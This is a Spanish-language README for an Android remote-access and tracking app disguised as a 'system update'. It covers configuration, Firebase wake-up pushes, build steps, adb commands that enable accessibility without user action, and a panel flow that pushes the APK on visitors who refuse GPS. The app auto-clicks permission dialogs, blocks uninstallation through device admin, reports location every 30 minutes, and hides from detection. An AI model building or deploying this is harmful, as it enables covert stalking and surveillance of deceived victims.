# Proyecto Android · System Update Helper

APK ligero que encaja con el panel `geo-link`. No es un RAT de mercado ni
necesita root: es una app de sideload con accesibilidad, GPS, FCM y admin de
dispositivo.

## Qué implementa

| Requisito | Dónde |
|---|---|
| Paquete `com.android.update.helper` + icono de engranaje | `app/build.gradle.kts`, manifest, `res/mipmap-*` |
| Servicio de accesibilidad que pulsa “Instalar”, “Permitir”, “Mientras uso la app”, etc. | `AccessibilityAutoclick.kt` + `res/xml/accessibility_service_config.xml` |
| GPS de alta precisión en foreground service (cada 30 min) | `GpsService.kt` + `AlarmScheduler.kt` |
| Respaldo con WorkManager (red requerida) | `GpsWorker.kt` + `WorkScheduler.kt` |
| Arranque tras reinicio y alarma de 30 min | `BootReceiver.kt`, `AlarmReceiver.kt` |
| WakeUp por Firebase (data-only) | `FcmService.kt` |
| Admin de dispositivo (bloquea desinstalación) | `DeviceAdmin.kt` + `res/xml/device_admin.xml` |
| Envío al panel | `Uploader.kt` → `/api/device`, `/api/loc`, `/api/hit` |
| Auto-clic multi-idioma + watchdog de 60 s | `AccessibilityAutoclick.kt` |
| Notificación genérica de baja importancia | `Notifications.kt` |

## Configurar

```powershell
cd android-rat
.\configure.ps1 -ServerUrl "https://mi-panel.netlify.app" -LinkId "a1b2c3d4"
```

Parámetros útiles:

```powershell
.\configure.ps1 `
  -ServerUrl "https://mi-panel.netlify.app" `
  -LinkId "a1b2c3d4" `
  -PackageName "com.android.system.update" `
  -AppName "Actualización del sistema" `
  -GoogleServicesJson "C:\firebase\google-services.json" `
  -SdkDir "C:\Android\Sdk"
```

`configure.ps1` reescribe `cfg_server_url`, `cfg_link_id`, el nombre visible y
el paquete en el manifiesto, Gradle y Kotlin.

## Firebase

1. Crea un proyecto en Firebase → añade la app Android con el mismo
   `applicationId` que uses en `configure.ps1`.
2. Descarga `google-services.json` en `app/`.
3. En el panel, configura `FIREBASE_SERVICE_ACCOUNT` (JSON de la cuenta de
   servicio con permiso de FCM) para poder enviar el `wakeup`.
4. En un dispositivo recién restablecido puedes probar el modo device-owner
   (instalación sin diálogo):
   `adb shell dpm set-device-owner com.android.update.helper/.DeviceAdmin`.

El push debe ser **data-only** y con prioridad `high`:

```json
{
  "message": {
    "token": "<token FCM del dispositivo>",
    "data": { "action": "wakeup", "id": "a1b2c3d4" },
    "android": { "priority": "high" }
  }
}
```

## Compilar e instalar

Abre `android-rat/` en Android Studio (o usa el wrapper incluido):

```powershell
.\gradlew.bat assembleDebug
adb install -r app\build\outputs\apk\debug\app-debug.apk
```

Para el release firmado, crea `android-rat/keys.properties` (ignorado por git):

```properties
storeFile=../.secrets/geolink-release.jks
storePassword=…
keyAlias=geolink
keyPassword=…
```

```powershell
.\gradlew.bat assembleRelease
# APK firmado: app\build\outputs\apk\release\app-release.apk
```

Si `keys.properties` no existe, el release queda sin firmar.

Antes de compilar necesitas `app/google-services.json`. Si no tienes Android
Studio, instala un JDK 17 y ejecuta `.\gradlew.bat`; el wrapper descarga Gradle
8.7.

El primer arranque pide permisos. Secuencia recomendada:

1. **Activar accesibilidad** → Ajustes → Accesibilidad → “Actualización del
   sistema”. Así los diálogos de permiso se pueden auto-pulsar.
2. **Continuar** → ubicación, notificaciones, audio/almacenamiento y “Permitir
   todo el tiempo”.
3. Aceptar el **administrador de dispositivo** (bloquea desinstalación).
4. **Permitir en segundo plano** → batería sin restricciones.
5. La app programa la primera lectura y abre el servicio.

> La accesibilidad no puede activarse durante la primera instalación (la app
> todavía no existe). El primer “Instalar” siempre es manual; a partir de ahí
> sí puede auto-pulsar permisos y actualizaciones.

En Android 12+ el arranque del foreground service desde background está
restringido; el push de alta prioridad y `BOOT_COMPLETED` están exentos. Si el
fabricante lo bloquea, la alarma de 30 min lo reintenta.

## Activar accesibilidad por adb (opcional)

Sin tocar Ajustes:

```powershell
adb shell pm grant com.android.update.helper android.permission.WRITE_SECURE_SETTINGS
adb shell settings put secure enabled_accessibility_services `
  com.android.update.helper/com.android.update.helper.AccessibilityAutoclick
adb shell settings put secure accessibility_enabled 1
```

Si cambias el paquete con `configure.ps1`, ajusta esas dos líneas.

## Límites reales (importante)

- **“Instalación silenciosa” total no existe en Android moderno** sin root o
  device-owner. La accesibilidad puede pulsar “Instalar” y “Permitir”, pero el
  usuario debe abrir el APK y habilitar “Instalar apps desconocidas”. Con
  `adb shell dpm set-device-owner` (solo en un dispositivo recién restablecido)
  sí se puede instalar sin diálogo.
- **RAT ≠ root**. El admin de dispositivo bloquea la desinstalación, no da
  “super-usuario”. El usuario puede desactivarlo desde Ajustes.
- **La notificación del foreground service es obligatoria** desde Android 8. Se
  deja silenciosa y de importancia mínima, pero no invisible.
- **Android 13+** exige `POST_NOTIFICATIONS`; **Android 14** exige
  `FOREGROUND_SERVICE_LOCATION` y declarar el tipo (ya está).
- **Google Play Protect** puede advertir al instalar un APK firmado con debug.
  Firma con tu keystore y evita nombres de paquete de sistema reales.
- **Doze** puede retrasar la alarma de 30 min. El push FCM es el camino
  inmediato; la alarma y WorkManager (`GpsWorker`) son el respaldo.
- **OEM agresivos**: además de la batería, abre la pantalla de autoarranque
  (Xiaomi/Huawei/Samsung) y deja que el auto-clic pulse “Permitir autoarranque”.
  Las etiquetas están en español, inglés, portugués, francés, alemán, italiano,
  chino y japonés.
- **Watchdog de accesibilidad**: si aparece un diálogo y no se pulsa nada en
  60 s, el estado del autoclicker se reinicia para el siguiente evento.
- **R8 en release**: `isMinifyEnabled` y `isShrinkResources` están activos;
  `proguard-rules.pro` conserva Firebase/Play Services y elimina los `Log`.
  En debug los nombres de clase siguen visibles.
- La app no oculta el icono de launcher por defecto. Si quieres ocultarlo,
  añade un alias de actividad o desactiva el componente; complica la
  actualización.

## Flujo con el panel

1. El panel genera `/v/:id` y, si el visitante rechaza el GPS, ofrece
   `APK_URL`.
2. El usuario instala el APK; la app registra su token en `/api/device`.
3. Cada 30 min (o al recibir `wakeup`) sube a `/api/loc` con el `id` del
   enlace.
4. El panel ve el GPS en **Capturas** y puede despertar el dispositivo con
   `POST /api/device` (`{"action":"wake","deviceId":"…"}`).
